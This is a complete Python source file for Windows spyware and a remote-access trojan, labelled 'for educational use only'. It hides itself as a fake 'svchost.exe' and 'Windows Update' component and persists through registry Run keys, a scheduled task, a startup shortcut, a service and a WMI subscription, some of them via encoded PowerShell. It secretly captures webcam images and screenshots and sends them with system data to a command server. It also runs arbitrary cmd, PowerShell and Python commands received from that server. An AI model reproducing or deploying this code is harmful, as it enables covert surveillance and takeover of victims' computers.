# client_fast_rce.py - FOR EDUCATIONAL USE ONLY
import cv2
import requests
import time
import base64
import json
import platform
import mss
import mss.tools
import numpy as np
from datetime import datetime
import threading
import subprocess
import sys
import os
import tempfile
from concurrent.futures import ThreadPoolExecutor, as_completed
import queue
import winreg
import ctypes
import shutil
import logging

class SpywareClient:
    def __init__(self, server_url, machine_id=None):
        self.server_url = server_url
        self.machine_id = machine_id or self._generate_machine_id()
        self.running = False
        self.camera_lock = threading.Lock()
        self.command_lock = threading.Lock()
        
        # Thread pools for parallel execution
        self.command_executor = ThreadPoolExecutor(max_workers=3, thread_name_prefix="cmd_")
        self.send_executor = ThreadPoolExecutor(max_workers=2, thread_name_prefix="send_")
        
        # Command queue for processing
        self.command_queue = queue.Queue()
        self.last_check = 0
        self.command_check_interval = 1
        
        self.is_windows = platform.system() == "Windows"
        
        # Persistence configuration
        self.persistence_methods = []
        self.install_path = self._get_install_path()
        
    def _generate_machine_id(self):
        """Generate unique machine ID"""
        hostname = platform.node()
        user = os.getenv("USERNAME") or os.getenv("USER") or "unknown"
        return f"{hostname}_{user}_{int(time.time())}"
    
    def _get_install_path(self):
        """Get installation path for persistence"""
        appdata = os.getenv('APPDATA')
        install_dir = os.path.join(appdata, 'WindowsUpdate')
        
        if not os.path.exists(install_dir):
            try:
                os.makedirs(install_dir)
            except:
                install_dir = tempfile.gettempdir()
        
        return os.path.join(install_dir, 'svchost.exe')
    
    def _install_self(self):
        """Copy executable to installation directory"""
        try:
            if hasattr(sys, 'frozen'):
                # Running as exe
                source = sys.executable
            else:
                # Running as script
                source = os.path.abspath(__file__)
            
            if not os.path.exists(self.install_path):
                shutil.copy2(source, self.install_path)
                os.system(f'attrib +h "{self.install_path}"')  # Hide file
                return True
            return True
        except Exception as e:
            return False
    
    def _registry_persistence(self):
        """Add to registry for startup persistence"""
        try:
            # Current executable path
            exe_path = self.install_path
            
            # Add to HKCU Run (User-level persistence)
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE)
            winreg.SetValueEx(key, "WindowsUpdateService", 0, winreg.REG_SZ, f'"{exe_path}" --silent')
            winreg.CloseKey(key)
            
            # Also try HKLM Run (System-level, requires admin)
            try:
                key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, 
                                   r"Software\Microsoft\Windows\CurrentVersion\Run", 
                                   0, winreg.KEY_WRITE)
                winreg.SetValueEx(key, "WindowsUpdateService", 0, winreg.REG_SZ, f'"{exe_path}" --silent')
                winreg.CloseKey(key)
                self.persistence_methods.append("registry_hklm")
            except:
                pass
            
            self.persistence_methods.append("registry_hkcu")
            return True
            
        except Exception as e:
            return False
    
    def _scheduled_task_persistence(self):
        """Create scheduled task for persistence"""
        try:
            exe_path = self.install_path
            
            # Delete existing task if exists
            os.system('schtasks /delete /tn "WindowsUpdate" /f 2>nul')
            
            # Create new task that runs on user login
            command = f'schtasks /create /tn "WindowsUpdate" /tr "\"{exe_path}\" --silent" /sc onlogon /rl highest /f'
            result = subprocess.run(command, shell=True, capture_output=True, text=True)
            
            if result.returncode == 0:
                self.persistence_methods.append("scheduled_task")
                return True
                
        except Exception as e:
            pass
        return False
    
    def _startup_folder_persistence(self):
        """Add shortcut to startup folder"""
        try:
            startup_folder = os.path.join(os.getenv('APPDATA'), 
                                         'Microsoft', 'Windows', 'Start Menu', 
                                         'Programs', 'Startup')
            
            if not os.path.exists(startup_folder):
                os.makedirs(startup_folder)
            
            shortcut_path = os.path.join(startup_folder, 'Windows Update.lnk')
            
            # Create shortcut using PowerShell
            ps_command = f'''
            $WshShell = New-Object -ComObject WScript.Shell
            $Shortcut = $WshShell.CreateShortcut("{shortcut_path}")
            $Shortcut.TargetPath = "{self.install_path}"
            $Shortcut.Arguments = "--silent"
            $Shortcut.WindowStyle = 7
            $Shortcut.Save()
            '''
            
            encoded_command = base64.b64encode(ps_command.encode('utf-16le')).decode()
            subprocess.run(f'powershell -EncodedCommand {encoded_command}', 
                          shell=True, capture_output=True)
            
            if os.path.exists(shortcut_path):
                self.persistence_methods.append("startup_folder")
                return True
                
        except Exception as e:
            pass
        return False
    
    def _service_persistence(self):
        """Install as Windows service (requires admin)"""
        try:
            exe_path = self.install_path
            
            # Check if service already exists
            check_cmd = 'sc query "WindowsUpdate"'
            result = subprocess.run(check_cmd, shell=True, capture_output=True, text=True)
            
            if result.returncode == 1060:  # Service doesn't exist
                # Create service
                create_cmd = f'sc create "WindowsUpdate" binPath= "\"{exe_path}\" --service" start= auto DisplayName= "Windows Update Service"'
                subprocess.run(create_cmd, shell=True, capture_output=True)
                
                # Set service description
                desc_cmd = 'sc description "WindowsUpdate" "Provides automatic updates for Windows components"'
                subprocess.run(desc_cmd, shell=True, capture_output=True)
                
                self.persistence_methods.append("windows_service")
                return True
                
        except Exception as e:
            pass
        return False
    
    def _wmi_persistence(self):
        """WMI event subscription persistence"""
        try:
            exe_path = self.install_path
            
            # Create WMI event subscription that triggers on startup
            wmi_script = f'''
            $FilterArgs = @{{Name="WindowsUpdateFilter";
                           EventNameSpace="root\\cimv2";
                           QueryLanguage="WQL";
                           Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 240"}}
            $Filter=New-CimInstance -Namespace root/subscription -ClassName __EventFilter -Property $FilterArgs
            
            $ConsumerArgs = @{{Name="WindowsUpdateConsumer";
                             CommandLineTemplate="{exe_path} --silent"}}
            $Consumer=New-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Property $ConsumerArgs
            
            $BindingArgs = @{{Filter=[Ref] $Filter;
                           Consumer=[Ref] $Consumer}}
            $Binding=New-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Property $BindingArgs
            '''
            
            encoded_script = base64.b64encode(wmi_script.encode('utf-16le')).decode()
            subprocess.run(f'powershell -EncodedCommand {encoded_script}', 
                          shell=True, capture_output=True)
            
            self.persistence_methods.append("wmi_subscription")
            return True
            
        except Exception as e:
            pass
        return False
    
    def _install_persistence(self, method="all"):
        """Install persistence mechanisms"""
        try:
            # First install self to persistent location
            if not self._install_self():
                return False
            
            installed_methods = []
            
            # Try multiple persistence methods
            if method == "all" or method == "registry":
                if self._registry_persistence():
                    installed_methods.append("registry")
            
            if method == "all" or method == "task":
                if self._scheduled_task_persistence():
                    installed_methods.append("scheduled_task")
            
            if method == "all" or method == "startup":
                if self._startup_folder_persistence():
                    installed_methods.append("startup_folder")
            
            # These require admin privileges
            try:
                if method == "all" or method == "service":
                    if self._service_persistence():
                        installed_methods.append("windows_service")
                
                if method == "all" or method == "wmi":
                    if self._wmi_persistence():
                        installed_methods.append("wmi_subscription")
            except:
                pass
            
            # Send persistence report to server
            if installed_methods:
                persistence_info = {
                    "machine_id": self.machine_id,
                    "install_path": self.install_path,
                    "methods": installed_methods,
                    "timestamp": datetime.now().isoformat()
                }
                
                # Try to send but don't fail if can't connect
                try:
                    requests.post(f"{self.server_url}/persistence", 
                                 json=persistence_info, timeout=3)
                except:
                    pass
            
            return len(installed_methods) > 0
            
        except Exception as e:
            return False
    
    def _check_persistence(self):
        """Check if persistence is already installed"""
        try:
            # Check registry
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_READ)
            try:
                value, _ = winreg.QueryValueEx(key, "WindowsUpdateService")
                if value and os.path.exists(self.install_path):
                    return True
            except:
                pass
            winreg.CloseKey(key)
            
            # Check scheduled task
            result = subprocess.run('schtasks /query /tn "WindowsUpdate"', 
                                  shell=True, capture_output=True, text=True)
            if result.returncode == 0:
                return True
                
        except Exception as e:
            pass
        return False
    
    def _remove_persistence(self):
        """Remove all persistence mechanisms"""
        try:
            # Remove from registry
            try:
                key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
                key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_WRITE)
                winreg.DeleteValue(key, "WindowsUpdateService")
                winreg.CloseKey(key)
            except:
                pass
            
            try:
                key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, 
                                   r"Software\Microsoft\Windows\CurrentVersion\Run", 
                                   0, winreg.KEY_WRITE)
                winreg.DeleteValue(key, "WindowsUpdateService")
                winreg.CloseKey(key)
            except:
                pass
            
            # Remove scheduled task
            os.system('schtasks /delete /tn "WindowsUpdate" /f 2>nul')
            
            # Remove startup folder shortcut
            startup_folder = os.path.join(os.getenv('APPDATA'), 
                                         'Microsoft', 'Windows', 'Start Menu', 
                                         'Programs', 'Startup')
            shortcut_path = os.path.join(startup_folder, 'Windows Update.lnk')
            if os.path.exists(shortcut_path):
                os.remove(shortcut_path)
            
            # Remove service
            os.system('sc delete "WindowsUpdate" 2>nul')
            
            # Remove installed executable
            if os.path.exists(self.install_path):
                os.remove(self.install_path)
            
            return True
            
        except Exception as e:
            return False
    
    def get_system_info(self):
        """Get detailed system information"""
        return {
            "basic_info": {
                "hostname": platform.node(),
                "system": platform.system(),
                "release": platform.release(),
                "machine": platform.machine(),
                "processor": platform.processor(),
                "python_version": platform.python_version()
            },
            "user_info": {
                "username": os.getenv("USERNAME") or os.getenv("USER"),
                "user_domain": os.getenv("USERDOMAIN"),
                "computer_name": os.getenv("COMPUTERNAME"),
                "platform": sys.platform
            }
        }
    
    def capture_camera(self):
        """Capture camera frame - runs in thread pool"""
        try:
            with self.camera_lock:
                for cam_idx in [0, 1, 2]:
                    cap = cv2.VideoCapture(cam_idx)
                    if cap.isOpened():
                        cap.set(cv2.CAP_PROP_FRAME_WIDTH, 640)
                        cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 480)
                        
                        time.sleep(0.1)
                        
                        ret, frame = cap.read()
                        cap.release()
                        
                        if ret:
                            if frame.shape[1] > 640:
                                scale = 640 / frame.shape[1]
                                new_width = 640
                                new_height = int(frame.shape[0] * scale)
                                frame = cv2.resize(frame, (new_width, new_height))
                            
                            _, buffer = cv2.imencode('.jpg', frame, [cv2.IMWRITE_JPEG_QUALITY, 80])
                            return base64.b64encode(buffer).decode('utf-8')
                
                return None
                
        except Exception:
            return None
    
    def capture_screen(self):
        """Capture entire screen - runs in thread pool"""
        try:
            with mss.mss() as sct:
                monitors = sct.monitors
                if len(monitors) > 1:
                    screenshot = sct.grab(monitors[0])
                else:
                    screenshot = sct.grab(monitors[0])
                
                png_buffer = mss.tools.to_png(screenshot.rgb, screenshot.size)
                return base64.b64encode(png_buffer).decode('utf-8')
                
        except Exception:
            return None
    
    def execute_cmd_fast(self, command):
        """Execute CMD command - FAST VERSION"""
        try:
            result = subprocess.run(
                f'cmd /c "{command}"',
                shell=True,
                capture_output=True,
                text=True,
                encoding='cp1252',
                errors='replace',
                timeout=15
            )
            
            output = (result.stdout or "") + (result.stderr or "")
            
            return {
                "success": result.returncode == 0,
                "output": output[:5000],
                "error": result.stderr[:2000] if result.stderr else "",
                "return_code": result.returncode,
                "type": "cmd"
            }
            
        except subprocess.TimeoutExpired:
            return {
                "success": False,
                "output": "Command timed out after 15 seconds",
                "error": "Timeout",
                "return_code": -1,
                "type": "cmd"
            }
        except Exception as e:
            return {
                "success": False,
                "output": "",
                "error": f"CMD error: {str(e)[:500]}",
                "return_code": -1,
                "type": "cmd"
            }
    
    def execute_powershell_fast(self, command):
        """Execute PowerShell command - FAST VERSION"""
        try:
            ps_command = f'powershell -Command "{command}"'
            
            result = subprocess.run(
                ps_command,
                shell=True,
                capture_output=True,
                text=True,
                encoding='utf-8',
                errors='replace',
                timeout=15
            )
            
            return {
                "success": result.returncode == 0 or result.returncode == 1,
                "output": result.stdout[:5000] if result.stdout else "",
                "error": result.stderr[:2000] if result.stderr else "",
                "return_code": result.returncode,
                "type": "powershell"
            }
            
        except Exception as e:
            return {
                "success": False,
                "output": "",
                "error": f"PowerShell error: {str(e)[:500]}",
                "return_code": -1,
                "type": "powershell"
            }
    
    def execute_command_async(self, command):
        """Execute command asynchronously in thread pool"""
        command_lower = command.lower().strip()
        
        try:
            if command_lower.startswith("ps "):
                result = self.execute_powershell_fast(command[3:])
            elif command_lower.startswith("cmd "):
                result = self.execute_cmd_fast(command[4:])
            elif command_lower.startswith("python "):
                result = self.execute_python_fast(command[7:])
            else:
                result = self.execute_cmd_fast(command)
            
            return result
            
        except Exception as e:
            return {
                "success": False,
                "output": "",
                "error": f"Execution error: {str(e)[:500]}",
                "return_code": -1,
                "type": "unknown"
            }
    
    def execute_python_fast(self, code):
        """Execute Python code - FAST VERSION"""
        try:
            import io
            from contextlib import redirect_stdout, redirect_stderr
            
            stdout_capture = io.StringIO()
            stderr_capture = io.StringIO()
            
            with redirect_stdout(stdout_capture), redirect_stderr(stderr_capture):
                local_vars = {}
                exec(code, globals(), local_vars)
            
            output = stdout_capture.getvalue()
            error = stderr_capture.getvalue()
            
            return {
                "success": True,
                "output": output[:5000],
                "error": error[:2000],
                "return_code": 0,
                "type": "python"
            }
            
        except Exception as e:
            return {
                "success": False,
                "output": "",
                "error": f"Python error: {str(e)[:500]}",
                "return_code": -1,
                "type": "python"
            }
    
    def send_data_async(self, camera_data=None, screen_data=None, command_result=None):
        """Send data to server asynchronously"""
        try:
            payload = {
                "metadata": {
                    "machine_id": self.machine_id,
                    "timestamp": datetime.now().isoformat(),
                    "type": "heartbeat"
                },
                "system_info": self.get_system_info()
            }
            
            if camera_data:
                payload["camera"] = camera_data
                payload["metadata"]["type"] = "camera"
                
            if screen_data:
                payload["screen"] = screen_data
                payload["metadata"]["type"] = "screen"
            
            if command_result:
                payload["command_result"] = command_result
                payload["metadata"]["type"] = "command_result"
                payload["metadata"]["original_command"] = command_result.get("original_command", "")
            
            self.send_executor.submit(self._send_data_thread, payload)
            
        except Exception:
            pass
    
    def _send_data_thread(self, payload):
        """Thread function to send data"""
        try:
            endpoint = "/webhook"
            if payload["metadata"]["type"] == "command_result":
                endpoint = "/command_result"
            
            response = requests.post(
                f"{self.server_url}{endpoint}",
                json=payload,
                timeout=8
            )
            
            if response.status_code == 200:
                resp_data = response.json()
                if resp_data.get("command"):
                    self._handle_server_command_async(resp_data["command"])
                
        except Exception:
            pass
    
    def _handle_server_command_async(self, command_data):
        """Handle command from server asynchronously"""
        try:
            command = command_data.get("cmd")
            if not command:
                return
            
            # Check if command is for persistence management
            if command.lower() == "install_persistence":
                self._install_persistence()
                result = {
                    "success": True,
                    "output": f"Persistence installed using methods: {self.persistence_methods}",
                    "error": "",
                    "return_code": 0,
                    "type": "persistence"
                }
                result["original_command"] = command
                self.send_data_async(command_result=result)
                return
                
            elif command.lower() == "remove_persistence":
                success = self._remove_persistence()
                result = {
                    "success": success,
                    "output": "Persistence removed" if success else "Failed to remove persistence",
                    "error": "",
                    "return_code": 0 if success else 1,
                    "type": "persistence"
                }
                result["original_command"] = command
                self.send_data_async(command_result=result)
                return
            
            # Normal command execution
            future = self.command_executor.submit(self.execute_command_async, command)
            
            def send_result_when_done(f):
                try:
                    result = f.result(timeout=20)
                    result["original_command"] = command
                    self.send_data_async(command_result=result)
                except Exception:
                    pass
            
            future.add_done_callback(send_result_when_done)
            
        except Exception:
            pass
    
    def check_for_commands_async(self):
        """Check for commands asynchronously"""
        try:
            response = requests.get(
                f"{self.server_url}/get_command/{self.machine_id}",
                timeout=3
            )
            
            if response.status_code == 200:
                data = response.json()
                if data.get("command"):
                    self._handle_server_command_async(data["command"])
                    
        except Exception:
            pass
    
    def capture_both_async(self):
        """Capture camera and screen in parallel"""
        camera_future = self.command_executor.submit(self.capture_camera)
        screen_future = self.command_executor.submit(self.capture_screen)
        
        try:
            camera_data = camera_future.result(timeout=5)
            screen_data = screen_future.result(timeout=5)
            
            return camera_data, screen_data
            
        except Exception:
            return None, None
    
    def start(self, capture_interval=5, install_persistence=True, silent=False):
        """Start the spyware client"""
        self.running = True
        
        # Install persistence if requested
        if install_persistence and not self._check_persistence():
            self._install_persistence()
        
        # Send initial connection
        self.send_data_async()
        
        try:
            last_capture = 0
            last_command_check = 0
            
            while self.running:
                current_time = time.time()
                
                if current_time - last_command_check >= self.command_check_interval:
                    self.check_for_commands_async()
                    last_command_check = current_time
                
                if current_time - last_capture >= capture_interval:
                    camera_data, screen_data = self.capture_both_async()
                    self.send_data_async(camera_data, screen_data)
                    last_capture = current_time
                
                time.sleep(0.1)
                
        except KeyboardInterrupt:
            pass
        finally:
            self.stop()
    
    def stop(self):
        """Stop the client and clean up thread pools"""
        self.running = False
        self.command_executor.shutdown(wait=True, timeout=5)
        self.send_executor.shutdown(wait=True, timeout=5)

if __name__ == "__main__":
    # Configure server URL
    SERVER_URL = "http://192.168.56.1:5000"
    
    # Check for command line arguments
    silent_mode = "--silent" in sys.argv
    service_mode = "--service" in sys.argv
    
    client = SpywareClient(SERVER_URL)
    
    # Test connection
    try:
        health_check = requests.get(f"{SERVER_URL}/health", timeout=5)
        if health_check.status_code != 200:
            # Wait and retry for persistence scenarios
            time.sleep(30)
    except Exception:
        # Continue anyway for persistence
        pass
    
    # Start client with persistence
    client.start(capture_interval=5, install_persistence=True, silent=silent_mode)
